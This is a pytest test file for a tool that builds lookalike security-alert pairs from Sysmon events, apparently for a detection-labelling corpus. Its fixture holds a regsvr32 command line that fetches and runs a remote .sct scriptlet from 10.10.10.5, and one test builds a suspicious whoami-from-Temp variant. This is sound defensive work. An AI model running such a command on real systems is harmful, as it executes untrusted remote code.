"""Tests for corpus.lookalike - templates, the rule re-check, and the direction balance."""

from __future__ import annotations

import json

import pytest

from corpus import lookalike
from corpus.models import Alert


def parent(command="\"C:\\windows\\system32\\regsvr32.exe\" /s /n /u "
                   "/i:http://10.10.10.5:8444/launcher.sct scrobj.dll", **event_fields) -> dict:
    event = {"Channel": "Microsoft-Windows-Sysmon/Operational", "EventID": "1",
             "CommandLine": command, "Image": "C:\\Windows\\System32\\regsvr32.exe",
             "ParentImage": "C:\\Windows\\System32\\cmd.exe"}
    event.update(event_fields)
    return {
        "alert_id": "A-000000000001", "origin": "real",
        "rule": {"rule_id": "00000000-0000-0000-0000-000000000001", "title": "Regsvr32 Rule",
                 "level": "high", "tags": []},
        "timestamp": "2020-07-22T03:27:53.548000Z", "host": "WKST-01", "user": "MORDOR\\pgustavo",
        "event": event,
        "provenance": {"dataset": "SDWIN-200721232741", "source_file": "events.json",
                       "record_index": 0, "template_id": None, "derived_from": None},
    }


def template(tid="LT-01") -> lookalike.Template:
    return next(t for t in lookalike.TEMPLATES if t.id == tid)


# ---- templates ---------------------------------------------------------------

def test_every_template_declares_its_direction_fields_and_reason():
    for item in lookalike.TEMPLATES:
        assert item.source_label in ("malicious", "benign")
        assert item.target_label != item.source_label
        assert item.changed_fields and len(item.reason) > 30


def test_both_directions_exist():
    directions = {(t.source_label, t.target_label) for t in lookalike.TEMPLATES}
    assert ("malicious", "benign") in directions
    assert ("benign", "malicious") in directions


def test_template_changes_only_the_fields_it_declares():
    original = parent()
    twin_event = template("LT-01").transform(original)
    changed = {k for k in set(original["event"]) | set(twin_event)
               if original["event"].get(k) != twin_event.get(k)}
    assert changed == set(template("LT-01").changed_fields)


def test_twin_keeps_the_parent_vocabulary_and_drops_the_remote_target():
    twin_event = template("LT-01").transform(parent())
    assert "http://10.10.10.5" not in twin_event["CommandLine"]
    assert twin_event["CommandLine"].startswith("\"C:\\windows\\system32\\regsvr32.exe\"")
    assert "example" not in twin_event["CommandLine"].lower()
    assert "test" not in twin_event["CommandLine"].lower()


def test_benign_to_malicious_template_moves_the_tool_and_the_parent_process():
    benign = parent(command="whoami.exe /groups", Image="C:\\Windows\\System32\\whoami.exe")
    twin_event = template("LT-05").transform(benign)
    assert "\\AppData\\Local\\Temp\\whoami.exe" in twin_event["Image"]
    assert twin_event["ParentImage"].endswith("wscript.exe")
    assert "pgustavo" in twin_event["Image"]      # the parent's own user, not a placeholder


# ---- one twin ----------------------------------------------------------------

def test_twin_is_a_valid_alert_paired_with_its_parent():
    twin, label = lookalike.build_twin(parent(), template("LT-01"), "P-007")
    assert isinstance(twin, Alert)
    assert twin.origin.value == "lookalike"
    assert twin.provenance.derived_from == "A-000000000001"
    assert twin.provenance.template_id == "LT-01"
    assert twin.alert_id != "A-000000000001"
    assert label.pair_id == "P-007"
    assert label.label.value == "benign"
    assert label.label_source.value == "lookalike_template"
    assert "changed CommandLine" in label.rationale


def test_twin_generation_is_reproducible():
    first, _ = lookalike.build_twin(parent(), template("LT-01"), "P-001")
    second, _ = lookalike.build_twin(parent(), template("LT-01"), "P-001")
    assert first.model_dump_json() == second.model_dump_json()


# ---- the rule re-check -------------------------------------------------------

class FakeChecker:
    def __init__(self, verdict):
        self.verdict = verdict

    def fires(self, rule_id, event):
        return self.verdict


@pytest.fixture
def workspace(tmp_path, monkeypatch):
    monkeypatch.setattr(lookalike, "ALERTS_DIR", tmp_path)
    monkeypatch.setattr(lookalike, "ALERTS_PATH", tmp_path / "real.jsonl")
    monkeypatch.setattr(lookalike, "LOOKALIKE_LABELS_PATH", tmp_path / "labels-lookalike.jsonl")

    def setup(alerts: list[dict], labels: list[dict], verdict=True):
        (tmp_path / "real.jsonl").write_text(
            "\n".join(json.dumps(a) for a in alerts) + "\n", encoding="utf-8")
        (tmp_path / "labels-mansi.jsonl").write_text(
            "\n".join(json.dumps(l) for l in labels) + "\n", encoding="utf-8")
        monkeypatch.setattr(lookalike, "RuleChecker", lambda: FakeChecker(verdict))
        return lookalike.generate()
    return setup


def label_for(alert_id: str, label: str) -> dict:
    return {"alert_id": alert_id, "label": label, "label_source": "manual_review",
            "rationale": "Protocol R3: decided from the command line and its parent process",
            "attack_techniques": [], "pair_id": None, "split": "unassigned",
            "labelled_by": "mansi", "labelled_at": "2026-09-19T00:00:00Z"}


def test_a_twin_the_rule_would_not_produce_is_rejected(workspace):
    twins, labels, summary = workspace([parent()], [label_for("A-000000000001", "malicious")],
                                       verdict=False)
    assert twins == [] and labels == []
    assert summary["counts"]["rejected"] == 1
    assert "would not have produced" in summary["rejected"][0]["reason"]


def test_a_twin_the_rule_still_produces_is_kept(workspace):
    twins, labels, summary = workspace([parent()], [label_for("A-000000000001", "malicious")])
    assert len(twins) == 1 and labels[0].label.value == "benign"
    assert summary["counts"]["rejected"] == 0


def test_unlabelled_alerts_are_never_used_as_parents(workspace):
    twins, _, summary = workspace([parent()], [])
    assert twins == [] and summary["counts"]["parents_labelled"] == 0


def test_a_disputed_parent_is_not_used(workspace, tmp_path, monkeypatch):
    (tmp_path / "labels-pratiksha.jsonl").write_text(
        json.dumps(label_for("A-000000000001", "benign")) + "\n", encoding="utf-8")
    twins, _, _ = workspace([parent()], [label_for("A-000000000001", "malicious")])
    assert twins == []      # the two labellers disagree: not settled, so no twin is built


def test_summary_reports_the_direction_balance(workspace):
    _, labels, summary = workspace([parent()], [label_for("A-000000000001", "malicious")])
    assert summary["counts"]["malicious_share"] == 0.0
    assert summary["policy"]["min_malicious_share"] == lookalike.MIN_MALICIOUS_SHARE
    assert summary["counts"]["benign_twins"] == len(labels)